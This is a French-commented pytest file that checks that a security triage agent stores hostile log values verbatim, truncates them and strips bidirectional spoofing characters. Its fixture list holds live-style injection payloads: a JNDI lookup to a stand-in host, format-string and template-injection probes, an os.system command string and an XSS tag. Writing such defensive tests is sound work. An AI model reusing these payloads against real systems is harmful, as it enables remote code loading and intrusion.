"""Données hostiles : une valeur lue dans un log est du texte, rien d'autre.

Aucune n'est interprétée (pas de `format`, de `%`, de gabarit ni d'`eval`) : les motifs de
gabarit arrivent tels quels dans l'alerte. Les valeurs affichées sont bornées, et les
caractères invisibles qui changent l'affichage (surcharges bidirectionnelles) sont retirés.
"""

import logging

import pytest
import redis.asyncio as aioredis
from sqlalchemy.ext.asyncio import AsyncSession, async_sessionmaker

from agents_support import (
    TriageRunner,
    alerts_of,
    create_org_with_source,
    ingest_event,
    secret_finding,
)
from clearsoc_agents.text import ELLIPSIS, bounded
from clearsoc_agents.triage import DESCRIPTION_MAX, TITLE_MAX

pytestmark = pytest.mark.docker

TEMPLATE_INJECTIONS = [
    "{0.__class__.__mro__}",
    "{organization_id}",
    "%s%s%s%n",
    "%(password)s",
    "${jndi:ldap://203.0.113.66/a}",
    "{{7*7}}",
    "__import__('os').system('id')",
    "<script>alert(1)</script>",
]


@pytest.mark.parametrize("payload", TEMPLATE_INJECTIONS)
async def test_template_syntax_in_a_log_is_stored_verbatim(
    seed_sessions: async_sessionmaker[AsyncSession],
    agent_sessions: async_sessionmaker[AsyncSession],
    redis: aioredis.Redis,
    run_triage: TriageRunner,
    payload: str,
) -> None:
    source = await create_org_with_source(seed_sessions)
    ev = secret_finding(message=f"commit {payload}", finding={"title": payload})
    await ingest_event(agent_sessions, redis, source, ev)
    await run_triage()

    [alert] = await alerts_of(agent_sessions, source.organization_id)
    assert alert.title == payload
    assert alert.description == f"commit {payload}"
    assert alert.rule_ids == ["R-SECRET-EXPOSED"]  # seule la règle qui a déclenché


async def test_long_values_are_truncated_with_an_ellipsis(
    seed_sessions: async_sessionmaker[AsyncSession],
    agent_sessions: async_sessionmaker[AsyncSession],
    redis: aioredis.Redis,
    run_triage: TriageRunner,
) -> None:
    source = await create_org_with_source(seed_sessions)
    ev = secret_finding(message="m" * 2_000, finding={"title": "t" * 256})
    await ingest_event(agent_sessions, redis, source, ev)
    await run_triage()

    [alert] = await alerts_of(agent_sessions, source.organization_id)
    assert len(alert.title) == TITLE_MAX
    assert alert.title.endswith(ELLIPSIS)
    assert len(alert.description) <= DESCRIPTION_MAX


async def test_invisible_and_bidi_characters_are_removed(
    seed_sessions: async_sessionmaker[AsyncSession],
    agent_sessions: async_sessionmaker[AsyncSession],
    redis: aioredis.Redis,
    run_triage: TriageRunner,
) -> None:
    source = await create_org_with_source(seed_sessions)
    # « facture<RLO>fdp.exe » s'afficherait « factureexe.pdf ».
    rlo, zwsp, lri = chr(0x202E), chr(0x200B), chr(0x2066)
    ev = secret_finding(finding={"title": f"facture{rlo}fdp.exe{zwsp}{lri}x"})
    await ingest_event(agent_sessions, redis, source, ev)
    await run_triage()

    [alert] = await alerts_of(agent_sessions, source.organization_id)
    assert alert.title == "facture fdp.exe x"


async def test_log_values_never_reach_the_logs(
    seed_sessions: async_sessionmaker[AsyncSession],
    agent_sessions: async_sessionmaker[AsyncSession],
    redis: aioredis.Redis,
    run_triage: TriageRunner,
    caplog: pytest.LogCaptureFixture,
) -> None:
    caplog.set_level(logging.DEBUG)
    source = await create_org_with_source(seed_sessions)
    marker = "VALEUR-HOSTILE-7f3a"
    await ingest_event(agent_sessions, redis, source, secret_finding(message=marker))
    await run_triage()
    assert marker not in caplog.text


def test_bounded_contract() -> None:
    assert bounded("  a \t b\n c  ", 50) == "a b c"
    assert bounded("ligne 1\n\n\tligne 2", 50, multiline=True) == "ligne 1\nligne 2"
    assert bounded("abcdef", 4) == "abc" + ELLIPSIS
    assert bounded("\x00\x07\x1b[31m", 10) == "[31m"
    with pytest.raises(ValueError, match="positive"):
        bounded("x", 0)
